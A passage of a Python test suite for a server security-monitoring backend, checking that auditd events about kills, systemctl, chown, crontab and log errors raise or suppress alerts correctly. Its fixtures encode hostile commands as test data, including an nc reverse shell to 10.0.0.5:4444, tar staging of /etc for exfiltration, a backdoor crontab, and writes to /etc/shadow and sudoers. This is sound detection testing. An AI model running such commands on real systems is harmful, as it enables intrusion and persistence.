                    (json.dumps([{"id": "proc:tomcat-tomcat", "name": "Tomcat", "unit_name": "", "pid": 837954, "status": "running"}]),)
                )
        db.save_detected_services(
            server_id=14,
            services_list=[{"id": "proc:tomcat-tomcat", "name": "Tomcat", "unit_name": "", "pid": None, "status": "stopped"}],
            event_ts=ts + 2.0,
        )
        merged = self._fetch_open_incidents(14)
        self.assertEqual(len(merged), 1, f"Interactive kill -9 <pid> must merge with service_stopped, got {merged}")
        self.assertEqual(merged[0]["severity"], "critical")
        self.assertIn("Service Terminated", merged[0]["title"])
        self.assertIn("kill -9 837954", merged[0]["title"])
        self.assertIn("govind.b", merged[0]["title"])

    def test_service_control_systemctl_filtering_and_correlation(self):
        """
        Verify interactive `systemctl` (`service_control`) ignores read-only `systemctl status ssh`,
        alerts CRITICAL on `systemctl restart ssh`, and merges `systemctl stop tomcat` with `service_stopped`.
        """
        ts = time.time() - 3.0
        st_hex = "systemctl\x00status\x00ssh".encode("utf-8").hex()
        rst_hex = "systemctl\x00restart\x00ssh".encode("utf-8").hex()
        stop_hex = "systemctl\x00stop\x00tomcat".encode("utf-8").hex()

        with patch.object(app_module, "_is_rule_enabled", return_value=True):
            app_module._check_unified_fim(14, {
                "audit_events": [{
                    "serial": 9301,
                    "epoch": ts,
                    "key": "service_control",
                    "auid": "1002",
                    "username": "govind.b",
                    "comm": "systemctl",
                    "exe": "/usr/bin/systemctl",
                    "line": f'type=SYSCALL msg=audit({ts:.3f}:9301): auid=1002 comm="systemctl" exe="/usr/bin/systemctl" key="service_control" proctitle={st_hex}',
                }],
                "file_changes": [],
            })
            self.assertEqual(len(self._fetch_open_incidents(14)), 0, "systemctl status must not alert")

            app_module._check_unified_fim(14, {
                "audit_events": [{
                    "serial": 9302,
                    "epoch": ts + 1.0,
                    "key": "service_control",
                    "auid": "1002",
                    "username": "govind.b",
                    "comm": "systemctl",
                    "exe": "/usr/bin/systemctl",
                    "line": f'type=SYSCALL msg=audit({ts+1:.3f}:9302): auid=1002 comm="systemctl" exe="/usr/bin/systemctl" key="service_control" proctitle={rst_hex}',
                }],
                "file_changes": [],
            })

            incs_14 = self._fetch_open_incidents(14)
            self.assertEqual(len(incs_14), 1)
            self.assertEqual(incs_14[0]["severity"], "critical")
            self.assertIn("systemctl restart ssh", incs_14[0]["title"])
            self.assertIn("govind.b", incs_14[0]["title"])

            app_module._check_unified_fim(15, {
                "audit_events": [{
                    "serial": 9303,
                    "epoch": ts,
                    "key": "service_control",
                    "auid": "1002",
                    "username": "govind.b",
                    "comm": "systemctl",
                    "exe": "/usr/bin/systemctl",
                    "line": f'type=SYSCALL msg=audit({ts:.3f}:9303): auid=1002 comm="systemctl" exe="/usr/bin/systemctl" key="service_control" proctitle={stop_hex}',
                }],
                "file_changes": [],
            })

        with db.get_db_connection() as conn:
            with conn.cursor() as cur:
                cur.execute(
                    "UPDATE servers SET detected_services = %s WHERE id = 15;",
                    (json.dumps([{"id": "systemd:tomcat", "name": "Tomcat", "unit_name": "tomcat.service", "pid": 4412, "status": "running"}]),)
                )
        db.save_detected_services(
            server_id=15,
            services_list=[{"id": "systemd:tomcat", "name": "Tomcat", "unit_name": "tomcat.service", "pid": None, "status": "stopped"}],
            event_ts=ts + 2.0,
        )
        incs_15 = self._fetch_open_incidents(15)
        self.assertEqual(len(incs_15), 1, f"systemctl stop tomcat + service_stopped must merge into 1 incident, got {incs_15}")
        self.assertEqual(incs_15[0]["severity"], "critical")
        self.assertIn("Service Terminated", incs_15[0]["title"])
        self.assertIn("systemctl stop tomcat", incs_15[0]["title"])
        self.assertIn("govind.b", incs_15[0]["title"])

    def test_killed_pid_resolves_tomcat_postgres_path_and_obj_pid(self):
        """
        Verify `kill -9 <pid>` automatically resolves WHICH service & instance path was killed:
        - Distinguishes multi-instance Tomcats (`/application/vcloud/apache-tomcat-9.0.98` vs `/application/ticket_raising/...`)
          even if port 8080 reused a new PID in the next push before detection ran.
        - Resolves PostgreSQL data directory (`/var/lib/postgresql/15/main`) and port (`5432`).
        - Resolves ephemeral (<15s) processes via kernel `type=OBJ_PID` `ocomm="sleep"`.
        - Renders target & path in both incident evidence_data and SES email HTML.
        """
        ts = time.time() - 3.0
        bash_hex = "-bash".encode("utf-8").hex()

        # Push N-1: two Tomcats + PostgreSQL live on server 14
        db.save_agent_data(14, {
            "cpu_percent": 5.0,
            "memory_percent": 20.0,
            "disk_percent": 15.0,
            "open_ports": [
                {
                    "port": 8080, "proto": "tcp", "process": "java", "pid": 1070958, "user": "govind.b",
                    "cmdline": "/usr/lib/jvm/java-8-openjdk-amd64/bin/java -Djava.util.logging.config.file=/application/vcloud/apache-tomcat-9.0.98/conf/l...",
                },
                {
                    "port": 8081, "proto": "tcp", "process": "java", "pid": 788415, "user": "sateesh.j",
                    "cmdline": "/usr/lib/jvm/java-8-openjdk-amd64/bin/java -Djava.util.logging.config.file=/application/ticket_raising/apache-tomcat-9.0...",
                },
                {
                    "port": 5432, "proto": "tcp", "process": "postgres", "pid": 2044, "user": "postgres",
                    "cmdline": "/usr/lib/postgresql/15/bin/postgres -D /var/lib/postgresql/15/main -c config_file=/etc/postgresql/15/main/postgresq...",
                },
            ],
            "processes": [
                {"pid": "1070958", "user": "govind.b", "cpu": 1.2, "memory": 4.0, "name": "/usr/lib/jvm/java-8-openjdk-amd64/bin/java -Djava.util.logging.config.file=/ap"},
            ],
        })

        # Push N: Tomcat restarted quickly on port 8080 -> port 8080 already shows NEW PID 1081234 BEFORE run_detection_engine!
        db.save_agent_data(14, {
            "cpu_percent": 4.0,
            "memory_percent": 20.0,
            "disk_percent": 15.0,
            "open_ports": [
                {
                    "port": 8080, "proto": "tcp", "process": "java", "pid": 1081234, "user": "govind.b",
                    "cmdline": "/usr/lib/jvm/java-8-openjdk-amd64/bin/java -Djava.util.logging.config.file=/application/vcloud/apache-tomcat-9.0.98/conf/l...",
                },
            ],
        })

        pid_tomcat_hex = f"{1070958:x}"
        pid_pg_hex = f"{2044:x}"
        pid_sleep_hex = f"{998811:x}"

        with patch.object(app_module, "_is_rule_enabled", return_value=True):
            app_module._check_unified_fim(14, {
                "audit_events": [
                    {
                        "serial": 9501, "epoch": ts, "key": "process_kill", "auid": "1742601308",
                        "username": "mannan.shariff", "effective_user": "govind.b", "comm": "bash", "exe": "/usr/bin/bash",
                        "line": (
                            f'type=SYSCALL msg=audit({ts:.3f}:9501): arch=c000003e syscall=62 success=yes exit=0 '
                            f'a0={pid_tomcat_hex} a1=9 auid=1742601308 uid=1002 pid=1079600 comm="bash" exe="/usr/bin/bash" '
                            f'key="process_kill" type=OBJ_PID msg=audit({ts:.3f}:9501): opid=1070958 ouid=1002 ocomm="java" '
                            f'type=PROCTITLE proctitle={bash_hex}'
                        ),
                    },
                    {
                        "serial": 9502, "epoch": ts + 1.0, "key": "process_kill", "auid": "1742601308",
                        "username": "mannan.shariff", "effective_user": "root", "comm": "bash", "exe": "/usr/bin/bash",
                        "line": (
                            f'type=SYSCALL msg=audit({ts+1:.3f}:9502): arch=c000003e syscall=62 success=yes exit=0 '
                            f'a0={pid_pg_hex} a1=9 auid=1742601308 uid=0 pid=1079601 comm="bash" exe="/usr/bin/bash" '
                            f'key="process_kill" type=PROCTITLE proctitle={bash_hex}'
                        ),
                    },
                    {
                        "serial": 9503, "epoch": ts + 2.0, "key": "process_kill", "auid": "1742601308",
                        "username": "mannan.shariff", "effective_user": "govind.b", "comm": "bash", "exe": "/usr/bin/bash",
                        "line": (
                            f'type=SYSCALL msg=audit({ts+2:.3f}:9503): arch=c000003e syscall=62 success=yes exit=0 '
                            f'a0={pid_sleep_hex} a1=9 auid=1742601308 uid=1002 pid=1079602 comm="bash" exe="/usr/bin/bash" '
                            f'key="process_kill" type=OBJ_PID msg=audit({ts+2:.3f}:9503): opid=998811 ouid=1002 ocomm="sleep" '
                            f'type=PROCTITLE proctitle={bash_hex}'
                        ),
                    },
                ],
                "file_changes": [],
            })

        incs = [i for i in self._fetch_open_incidents(14) if "AUDIT_PROCESS_KILL" in (i.get("dedup_key") or "")]
        self.assertEqual(len(incs), 3, f"Expected 3 distinct killed-PID incidents, got {incs}")

        by_title = {i["title"]: json.loads(i["evidence_data"] or "{}") for i in incs}
        tomcat_match = [(t, ev) for t, ev in by_title.items() if "1070958" in t]
        pg_match = [(t, ev) for t, ev in by_title.items() if "2044" in t]
        sleep_match = [(t, ev) for t, ev in by_title.items() if "998811" in t]

        self.assertEqual(len(tomcat_match), 1)
        t_title, t_ev = tomcat_match[0]
        self.assertIn("Tomcat: /application/vcloud/apache-tomcat-9.0.98", t_title)
        self.assertEqual(t_ev.get("target_service"), "Tomcat")
        self.assertEqual(t_ev.get("target_instance_path"), "/application/vcloud/apache-tomcat-9.0.98")
        self.assertEqual(t_ev.get("target_ports"), [8080])
        self.assertEqual(t_ev.get("target_user"), "govind.b")
        self.assertEqual(t_ev.get("target_pid"), 1070958)

        self.assertEqual(len(pg_match), 1)
        p_title, p_ev = pg_match[0]
        self.assertIn("PostgreSQL: /var/lib/postgresql/15/main", p_title)
        self.assertEqual(p_ev.get("target_service"), "PostgreSQL")
        self.assertEqual(p_ev.get("target_instance_path"), "/var/lib/postgresql/15/main")
        self.assertEqual(p_ev.get("target_ports"), [5432])

        self.assertEqual(len(sleep_match), 1)
        s_title, s_ev = sleep_match[0]
        self.assertIn("kill -9 998811 -> sleep", s_title)
        self.assertEqual(s_ev.get("target_service"), "sleep")
        self.assertEqual(s_ev.get("target_pid"), 998811)

        html = ses_mailer.build_alert_html(
            alert_id=3480,
            alert_title=t_title,
            alert_type="AUDIT_PROCESS_KILL",
            message=t_ev.get("why_it_fired", ""),
            severity="CRITICAL",
            timestamp="2026-11-26 16:40:00",
            server_ip="192.168.150.23",
            hostname="JVVNL- Vcloudengine -2",
            llm_data=None,
        )
        self.assertIn("Target:", html)
        self.assertIn("/application/vcloud/apache-tomcat-9.0.98", html)

    def test_no_false_positives_on_fchown_sudo_or_pg_truncate_logs_while_tomcat_oom_alerts(self):
        """
        Verify:
        1) Raw auditd `SYSCALL=fchown ... UID="root"` with bash `proctitle=-bash` and benign `sudo su`
           do NOT fire `Ownership Changed to Root` (CHOWN_ROOT).
        2) Actual CLI `chown root:root /etc/passwd` still triggers CHOWN_ROOT with decoded command text.
        3) Generic `"TRUNCATE"` / `DROP TABLE` log lines do NOT fire `PG_DB_DELETED` on Server SIEM,
           while Tomcat `catalina.out` `OutOfMemoryError` STILL triggers CRITICAL `TOMCAT_CRITICAL_ERROR`
           (and OS logs mentioning `tomcat` do not trigger Tomcat errors).
        """
        ts = time.time() - 2.0
        bash_hex = "-bash".encode("utf-8").hex()
        chown_hex = "chown\x00root:root\x00/etc/passwd".encode("utf-8").hex()

        with patch.object(app_module, "_is_rule_enabled", return_value=True):
            # 1) fchown + sudo su + random "TRUNCATE" log + OS syslog mentioning tomcat OutOfMemoryError -> 0 incidents!
            app_module._check_sudo_misuse(14, {
                "sudo_events": [
                    {"user": "mannan.shariff", "line": "Nov 26 18:10:00 host sudo: mannan.shariff : TTY=pts/1 ; USER=root ; COMMAND=/bin/su"},
                ],
                "audit_events": [{
                    "serial": 9601, "epoch": ts, "key": "perm_mod", "auid": "1742601308",
                    "username": "mannan.shariff", "comm": "bash", "exe": "/usr/bin/bash",
                    "line": f'type=SYSCALL msg=audit({ts:.3f}:9601): syscall=93 success=yes auid=1742601308 comm="bash" exe="/usr/bin/bash" key="perm_mod" ARCH=x86_64 SYSCALL=fchown AUID="mannan.shariff" UID="root" EUID="root" type=PROCTITLE proctitle={bash_hex}',
                }],
                "log_lines": [],
            })
            app_module._analyze_application_and_db_logs(14, {
                "logs": [
                    {"line": '"TRUNCATE"', "source": "/application/ticket/catalina.out", "log_type": "tomcat"},
                    {"line": "DROP TABLE audit_temp;", "source": "/var/log/syslog", "log_type": "os"},
                    {"line": "java.lang.OutOfMemoryError mentioning tomcat user session", "source": "/var/log/syslog", "log_type": "os"},
                ],
                "log_lines": ['"TRUNCATE"', "GRANT ALL PRIVILEGES ON test.*"],
            })

            self.assertEqual(len(self._fetch_open_incidents(14)), 0, f"Unexpected FP incidents: {self._fetch_open_incidents(14)}")

            # 2) Genuine CLI `chown root:root /etc/passwd` + real Tomcat OutOfMemoryError -> 2 CRITICAL incidents
            app_module._check_sudo_misuse(15, {
                "audit_events": [{
                    "serial": 9602, "epoch": ts + 1.0, "key": "perm_mod", "auid": "1742601308",
                    "username": "mannan.shariff", "comm": "chown", "exe": "/usr/bin/chown",
                    "line": f'type=SYSCALL msg=audit({ts+1:.3f}:9602): syscall=92 auid=1742601308 comm="chown" exe="/usr/bin/chown" key="perm_mod" UID="root" type=PROCTITLE proctitle={chown_hex}',
                }],
            })
            app_module._analyze_application_and_db_logs(15, {
                "logs": [
                    {"line": "Exception in thread main java.lang.OutOfMemoryError: Java heap space", "source": "/application/vcloud/catalina.out", "log_type": "tomcat"},
                ],
            })

        incs_15 = self._fetch_open_incidents(15)
        self.assertEqual(len(incs_15), 2, f"Expected CHOWN_ROOT + TOMCAT_CRITICAL_ERROR, got {incs_15}")
        titles = [i["title"] for i in incs_15]
        descs = [i["description"] for i in incs_15]
        self.assertTrue(any("Ownership Changed to Root" in t for t in titles))
        self.assertTrue(any("chown root:root /etc/passwd" in d for d in descs))
        self.assertTrue(any("Application Fatal Error Alert — vcloud" in t for t in titles))
        self.assertTrue(any("/application/vcloud/catalina.out" in d for d in descs))
        self.assertTrue(all(i["severity"] == "critical" for i in incs_15))

    def test_multi_tomcat_instances_distinguished_and_deduped_cleanly(self):
        app_module._dedup_alerts_cache.clear()
        with patch.object(app_module, "_is_rule_enabled", return_value=True):
            app_module._analyze_application_and_db_logs(14, {
                "logs": [
                    {"line": 'Exception in thread "pool-6-thread-1" java.lang.OutOfMemoryError: GC overhead limit exceeded', "source": "/application/jasper/apache-tomcat-9/logs/catalina.out", "log_type": "tomcat"},
                    {"line": 'Exception in thread "pool-6-thread-2" java.lang.OutOfMemoryError: GC overhead limit exceeded', "source": "/application/jasper/apache-tomcat-9/logs/catalina.out", "log_type": "tomcat"},
                    {"line": 'Exception in thread "http-nio-8082" java.lang.OutOfMemoryError: Java heap space', "source": "/application/jasper-filter/apache-tomcat-9/logs/catalina.out", "log_type": "tomcat"},
                ],
            })
        incs_14 = self._fetch_open_incidents(14)
        self.assertEqual(len(incs_14), 2, f"Expected 1 incident per distinct Tomcat instance, got {incs_14}")
        titles_14 = {i["title"] for i in incs_14}
        self.assertIn("Application Fatal Error Alert — jasper / apache-tomcat-9", titles_14)
        self.assertIn("Application Fatal Error Alert — jasper-filter / apache-tomcat-9", titles_14)

    def test_duplicate_unsourced_log_lines_suppressed_when_structured_logs_present(self):
        """Agent payloads send both structured `logs` (with source) and mirror `log_lines` (no source): only the sourced alert should fire."""
        app_module._dedup_alerts_cache.clear()
        line = '05-Dec-2026 21:26:53.938 SEVERE [main] java.lang.OutOfMemoryError: Java heap space in org.apache.catalina.startup'
        with patch.object(app_module, "_is_rule_enabled", return_value=True):
            app_module._analyze_application_and_db_logs(15, {
                "logs": [
                    {
                        "line": line,
                        "source": "/application/jasper_filter/apache-tomcat-9.0.98/logs/catalina.out",
                        "log_type": "tomcat",
                    },
                ],
                "log_lines": [line],
            })
        incs_15 = self._fetch_open_incidents(15)
        self.assertEqual(len(incs_15), 1, f"Expected single sourced incident without old duplicate alert, got {incs_15}")
        self.assertEqual(incs_15[0]["title"], "Application Fatal Error Alert — jasper_filter / apache-tomcat-9.0.98")
        self.assertIn("[Log Source: /application/jasper_filter/apache-tomcat-9.0.98/logs/catalina.out]", incs_15[0]["description"])

    def test_readonly_crontab_list_and_option2_system_daemon_filters(self):
        """
        Verify Option 2 system daemon policy + read-only crontab filter:
        - `crontab -l` / `crontab -u root -l` produces 0 incidents even for humans, while `crontab -e`
          and `crontab /tmp/backdoor.cron` (human/root SSH `auid=0`) still fire CRITICAL.
        - Routine `system daemon` (`AUID: 4294967295`) activity (`dpkg` mac-policy, perm_mod, tar,
          crontab, curl, base64, firewall_change) is muted cleanly (0 incidents).
        - High-signal RCE/backdoor events under `system daemon` (`4294967295`) — `nc` (`c2_tools`),
          `/root/.ssh/authorized_keys`, `/etc/shadow`, and `/etc/sudoers` — STILL fire CRITICAL.
        """
        ts = time.time() - 3.0
        cron_l_hex = "crontab\x00-l".encode("utf-8").hex()
        cron_ul_hex = "crontab\x00-u\x00root\x00-l".encode("utf-8").hex()
        tar_dpkg_hex = "tar\x00-x\x00-f\x00-\x00--warning=no-timestamp".encode("utf-8").hex()
        b64_hex = "base64\x00-d".encode("utf-8").hex()
        curl_hex = "curl\x00-s\x00https://example.com".encode("utf-8").hex()

        cron_e_hex = "crontab\x00-e".encode("utf-8").hex()
        cron_file_hex = "crontab\x00/tmp/backdoor.cron".encode("utf-8").hex()
        tar_create_hex = "tar\x00-czf\x00/tmp/exfil.tar.gz\x00/etc".encode("utf-8").hex()
        nc_hex = "nc\x0010.0.0.5\x004444\x00-e\x00/bin/bash".encode("utf-8").hex()

        # Helper invariants remain accurate
        self.assertTrue(app_module._is_benign_daemon_tar_extract("tar -x -f - --warning=no-timestamp", "4294967295"))
        self.assertFalse(app_module._is_benign_daemon_tar_extract("tar -czf /tmp/x.tgz /etc", "4294967295"))

        with patch.object(app_module, "_is_rule_enabled", return_value=True):
            # Server 14: benign human `crontab -l` + noisy `system daemon` (4294967295) events -> 0 incidents
            app_module._check_unified_fim(14, {
                "audit_events": [
                    {"serial": 9701, "epoch": ts, "key": "scheduled_tasks_cmd", "auid": "1742601308", "username": "mannan.shariff", "comm": "crontab", "exe": "/usr/bin/crontab", "line": f'type=SYSCALL msg=audit({ts:.3f}:9701): auid=1742601308 comm="crontab" exe="/usr/bin/crontab" key="scheduled_tasks_cmd" proctitle={cron_ul_hex}'},
                    {"serial": 9702, "epoch": ts + 1, "key": "scheduled_tasks_cmd", "auid": "4294967295", "username": "root", "comm": "crontab", "exe": "/usr/bin/crontab", "line": f'type=SYSCALL msg=audit({ts+1:.3f}:9702): auid=4294967295 comm="crontab" exe="/usr/bin/crontab" key="scheduled_tasks_cmd" proctitle={cron_l_hex}'},
                    {"serial": 9703, "epoch": ts + 2, "key": "archive_staging", "auid": "4294967295", "username": "root", "comm": "tar", "exe": "/usr/bin/tar", "line": f'type=SYSCALL msg=audit({ts+2:.3f}:9703): auid=4294967295 comm="tar" exe="/usr/bin/tar" key="archive_staging" proctitle={tar_dpkg_hex}'},
                    {"serial": 9704, "epoch": ts + 3, "key": "MAC-policy", "auid": "4294967295", "username": "root", "comm": "dpkg", "exe": "/usr/bin/dpkg", "path": "/etc/apparmor.d/usr.bin.test", "line": f'type=SYSCALL msg=audit({ts+3:.3f}:9704): auid=4294967295 comm="dpkg" exe="/usr/bin/dpkg" name="/etc/apparmor.d/usr.bin.test" key="MAC-policy"'},
                    {"serial": 9705, "epoch": ts + 4, "key": "perm_mod", "auid": "4294967295", "username": "root", "comm": "pulseaudio", "exe": "/usr/bin/pulseaudio", "path": "/run/user/1000/pulse", "line": f'type=SYSCALL msg=audit({ts+4:.3f}:9705): auid=4294967295 comm="pulseaudio" exe="/usr/bin/pulseaudio" name="/run/user/1000/pulse" key="perm_mod"'},
                    {"serial": 9706, "epoch": ts + 5, "key": "obfuscated_exec", "auid": "4294967295", "username": "root", "comm": "base64", "exe": "/usr/bin/base64", "line": f'type=SYSCALL msg=audit({ts+5:.3f}:9706): auid=4294967295 comm="base64" exe="/usr/bin/base64" key="obfuscated_exec" proctitle={b64_hex}'},
                    {"serial": 9707, "epoch": ts + 6, "key": "recon_tools", "auid": "4294967295", "username": "root", "comm": "curl", "exe": "/usr/bin/curl", "line": f'type=SYSCALL msg=audit({ts+6:.3f}:9707): auid=4294967295 comm="curl" exe="/usr/bin/curl" key="recon_tools" proctitle={curl_hex}'},
                ],
                "file_changes": [],
            })
            self.assertEqual(len(self._fetch_open_incidents(14)), 0, f"Expected 0 incidents for benign crontab -l / daemon maintenance, got {self._fetch_open_incidents(14)}")

            # Server 15: human actions + root SSH + Option 2 daemon RCE backdoors -> all 7 fire CRITICAL
            app_module._check_unified_fim(15, {
                "audit_events": [
                    {"serial": 9711, "epoch": ts, "key": "c2_tools", "auid": "4294967295", "username": "root", "comm": "nc", "exe": "/usr/bin/nc", "line": f'type=SYSCALL msg=audit({ts:.3f}:9711): auid=4294967295 comm="nc" exe="/usr/bin/nc" key="c2_tools" proctitle={nc_hex}'},
                    {"serial": 9712, "epoch": ts + 1, "key": "ssh_persistence", "auid": "4294967295", "username": "root", "comm": "tee", "exe": "/usr/bin/tee", "path": "/root/.ssh/authorized_keys", "line": f'type=SYSCALL msg=audit({ts+1:.3f}:9712): auid=4294967295 comm="tee" exe="/usr/bin/tee" name="/root/.ssh/authorized_keys" key="ssh_persistence"'},
                    {"serial": 9713, "epoch": ts + 2, "key": "identity", "auid": "4294967295", "username": "root", "comm": "python3", "exe": "/usr/bin/python3", "path": "/etc/shadow", "line": f'type=SYSCALL msg=audit({ts+2:.3f}:9713): auid=4294967295 comm="python3" exe="/usr/bin/python3" name="/etc/shadow" key="identity"'},
                    {"serial": 9714, "epoch": ts + 3, "key": "scope", "auid": "4294967295", "username": "root", "comm": "tee", "exe": "/usr/bin/tee", "path": "/etc/sudoers", "line": f'type=SYSCALL msg=audit({ts+3:.3f}:9714): auid=4294967295 comm="tee" exe="/usr/bin/tee" name="/etc/sudoers" key="scope"'},
                    {"serial": 9715, "epoch": ts + 4, "key": "scheduled_tasks_cmd", "auid": "1742601308", "username": "mannan.shariff", "comm": "crontab", "exe": "/usr/bin/crontab", "line": f'type=SYSCALL msg=audit({ts+4:.3f}:9715): auid=1742601308 comm="crontab" exe="/usr/bin/crontab" key="scheduled_tasks_cmd" proctitle={cron_e_hex}'},
                    {"serial": 9716, "epoch": ts + 5, "key": "scheduled_tasks_cmd", "auid": "0", "username": "root", "comm": "crontab", "exe": "/usr/bin/crontab", "line": f'type=SYSCALL msg=audit({ts+5:.3f}:9716): auid=0 comm="crontab" exe="/usr/bin/crontab" key="scheduled_tasks_cmd" proctitle={cron_file_hex}'},
                    {"serial": 9717, "epoch": ts + 6, "key": "archive_staging", "auid": "1742601308", "username": "mannan.shariff", "comm": "tar", "exe": "/usr/bin/tar", "line": f'type=SYSCALL msg=audit({ts+6:.3f}:9717): auid=1742601308 comm="tar" exe="/usr/bin/tar" key="archive_staging" proctitle={tar_create_hex}'},
                ],
                "file_changes": [],
            })

        incs_15 = self._fetch_open_incidents(15)
        self.assertEqual(len(incs_15), 7, f"Expected all 7 RCE backdoor + human + root SSH incidents, got {incs_15}")
        self.assertTrue(all(i["severity"] == "critical" for i in incs_15))

    def test_system_daemon_benign_chmod_sudoers_suppressed_while_unsafe_still_alerts(self):
        """Benign system daemon (auid=4294967295) chmod 0440 on /etc/sudoers must NOT alert, even via FIM path."""
        ts = time.time() - 2.0
        safe_chmod_hex = "chmod\x000440\x00/etc/sudoers".encode("utf-8").hex()
        unsafe_chmod_hex = "chmod\x00777\x00/etc/sudoers".encode("utf-8").hex()

        with patch.object(app_module, "_is_rule_enabled", return_value=True):
            # Server 14: benign daemon chmod via BOTH audit_events AND file_changes FIM correlation -> 0 incidents
            app_module._check_unified_fim(14, {
                "audit_events": [
                    {
                        "serial": 9801, "epoch": ts, "key": "scope", "auid": "4294967295",
                        "username": "root", "comm": "chmod", "exe": "/usr/bin/chmod", "path": "/etc/sudoers",
                        "line": f'type=SYSCALL msg=audit({ts:.3f}:9801): syscall=53 auid=4294967295 comm="chmod" exe="/usr/bin/chmod" name="/etc/sudoers" key="scope" proctitle={safe_chmod_hex}',
                    },
                ],
                "file_changes": [
                    {"path": "/etc/sudoers", "type": "modified", "detail": "permissions refreshed"},
                ],
            })
            self.assertEqual(len(self._fetch_open_incidents(14)), 0, f"Benign daemon chmod /etc/sudoers must produce 0 incidents, got {self._fetch_open_incidents(14)}")

            # Server 15: daemon making /etc/sudoers world-writable (chmod 777) MUST still fire CRITICAL
            app_module._check_unified_fim(15, {
                "audit_events": [
                    {
                        "serial": 9802, "epoch": ts + 1, "key": "scope", "auid": "4294967295",
                        "username": "root", "comm": "chmod", "exe": "/usr/bin/chmod", "path": "/etc/sudoers",
                        "line": f'type=SYSCALL msg=audit({ts+1:.3f}:9802): syscall=53 auid=4294967295 comm="chmod" exe="/usr/bin/chmod" name="/etc/sudoers" key="scope" proctitle={unsafe_chmod_hex}',
                    },
                ],
                "file_changes": [],
            })
            incs_15 = self._fetch_open_incidents(15)
            self.assertEqual(len(incs_15), 1, f"Unsafe daemon chmod 777 /etc/sudoers should fire CRITICAL, got {incs_15}")
            self.assertEqual(incs_15[0]["severity"], "critical")

    @staticmethod
    def _find_functional_bash():
        import shutil
        import subprocess
        for candidate in (
            "/usr/bin/bash",
            "/bin/bash",
            os.path.join(os.environ.get("LOCALAPPDATA", ""), "Programs", "Git", "bin", "bash.exe"),
            r"C:\Program Files\Git\bin\bash.exe",
            shutil.which("bash"),
        ):
            if (
                candidate
                and os.path.exists(candidate)
                and "system32" not in candidate.lower()
                and "windowsapps" not in candidate.lower()
            ):
                try:
                    probe = subprocess.run([candidate, "-c", "true"], capture_output=True, text=True, timeout=5)
                    if probe.returncode == 0:
                        return candidate
                except Exception:
                    pass
        return None

    def test_audit_rules_guard_missing_paths_and_verify_kernel_load(self):
        """
        Verify split auditd configuration, overflow safety, busy-binary filtering,
        real-user watches, backup preservation, and kernel load verification:
        - `10-securepulse-base.rules` holds `-D`, `-b 8192`, `-f 0`, `-r 200`, `-i`, and `--backlog_wait_time 0`.
        - `50-securepulse.rules` (`AUDIT_EOF`) has ZERO unguarded `-w <path>` watches and NO `-D`.
        - Busy binaries (`java`, `postgres`) emit `-a never,exit` BEFORE human-only (`auid>=1000`) dir watches.
        - Existing customer rule files (e.g. `99-cis.rules`) are moved to backup, not deleted.
        """
        class MockRequest:
            method = "GET"
            base_url = "https://soc.bsmartone.com:3443/"
            query_params = {}
            headers = {}

        coro = app_module.update_audit_rules_script(MockRequest())
        try:
            coro.send(None)
            resp = None
        except StopIteration as e:
            resp = e.value

        script = resp.body.decode("utf-8")

        # 1. Base file (`10-securepulse-base.rules`) carries buffer, silent overflow, rate limit, -i
        base_start = "cat << 'BASE_EOF' > \"$BASE_FILE\"\n"
        base_end = "\nBASE_EOF"
        self.assertIn(base_start, script)
        base_body = script.split(base_start, 1)[1].split(base_end, 1)[0]
        base_lines = [ln.strip() for ln in base_body.splitlines()]
        for directive in ("-D", "-b 8192", "-f 0", "-r 200", "-i"):
            self.assertIn(directive, base_lines, f"Base file missing required directive: {directive}")
        self.assertIn("--backlog_wait_time 0", script)

        # 2. Rules file (`AUDIT_EOF` -> 50-securepulse.rules) has NO -D and ZERO unguarded -w watches
        start_marker = "cat << 'AUDIT_EOF' > \"$RULES_FILE\"\n"
        end_marker = "\nAUDIT_EOF"
        self.assertIn(start_marker, script)
        heredoc_body = script.split(start_marker, 1)[1].split(end_marker, 1)[0]
        heredoc_lines = [ln.strip() for ln in heredoc_body.splitlines()]

        self.assertNotIn("-D", heredoc_lines, "50-securepulse.rules must NOT contain -D (already in 10-securepulse-base.rules)")
        unguarded_watches = [ln for ln in heredoc_lines if ln.startswith("-w ")]
        self.assertEqual(
            unguarded_watches, [],
            f"All `-w <path>` watches must be guarded via add_path_watch/add_exec_rule, found: {unguarded_watches}",
        )

        # Critical paths that commonly vary by distro/server role must be guarded
        for guarded_path in (
            "/etc/ssh/sshd_config.d", "/etc/netplan/", "/etc/apparmor/", "/etc/apparmor.d/",
            "/etc/selinux/", "/etc/cron.hourly/", "/var/spool/cron/", "/var/log/faillog",
            "/var/log/lastlog", "/var/run/utmp",
        ):
            self.assertIn(f"add_path_watch {guarded_path} ", script)
        for user_dir in ("/application", "/data", "/home"):
            self.assertIn(f"add_user_dir_watch {user_dir} ", script)
        for resolved_bin in ("usermod", "insmod", "rmmod", "modprobe", "chattr"):
            self.assertIn(f"add_exec_rule {resolved_bin} ", script)
        self.assertIn("discover_busy_bins", script)
        self.assertIn("-a never,exit -F arch=b64 -F exe=$bin -F dir=$d_real", script)
        self.assertIn("-a never,exit -F arch=b64 -S kill -F exe=$sysd_real", script)
        self.assertIn("-a never,exit -F arch=b64 -F exe=$hbin -F dir=$home_real", script)
        self.assertLess(
            script.index("-a never,exit -F arch=b64 -S kill -F exe=$sysd_real"),
            script.index('append_unique_rule "-a always,exit -F arch=b64 -S kill -F a1=9 -F auid>=1000 -F auid!=-1 -k process_kill"'),
        )
        self.assertLess(
            script.index("-a never,exit -F arch=b64 -F exe=$hbin -F dir=$home_real"),
            script.index("add_user_dir_watch /home home_mod"),
        )
        self.assertIn("if [ -e /root/.ssh/authorized_keys ]; then", script)
        self.assertIn("elif [ -d /root/.ssh ]; then", script)
        self.assertIn("if [ -e /root/.bash_history ]; then", script)

        # Ordering: never-rules for busy binaries must come strictly before custom directory watches
        self.assertLess(
            script.index("-a never,exit -F arch=b64 -F exe=$bin -F dir=$d_real"),
            script.index("add_user_dir_watch /application app_mod"),
        )

        # Kernel verification & retry safeguards
        self.assertIn("auditctl -c -R", script)
        self.assertIn("HAS_KILL_RULE=", script)
        self.assertIn("process_kill=$KILL_RULES_ACTIVE, service_control=$SVC_RULES_ACTIVE", script)
        self.assertIn("grep -vcE '^(No rules)?$' || true", script)
        self.assertNotIn("grep -vc '^No rules$' || echo \"0\"", script)
        self.assertIn("locked immutable (enabled 2)", script)
        self.assertIn("exit 1", script)
        self.assertIn("BEFORE_COUNT=${BEFORE_COUNT:-0}", script)
        self.assertIn("AFTER_COUNT=${AFTER_COUNT:-0}", script)
        self.assertNotIn("{APP_BRAND}", script)
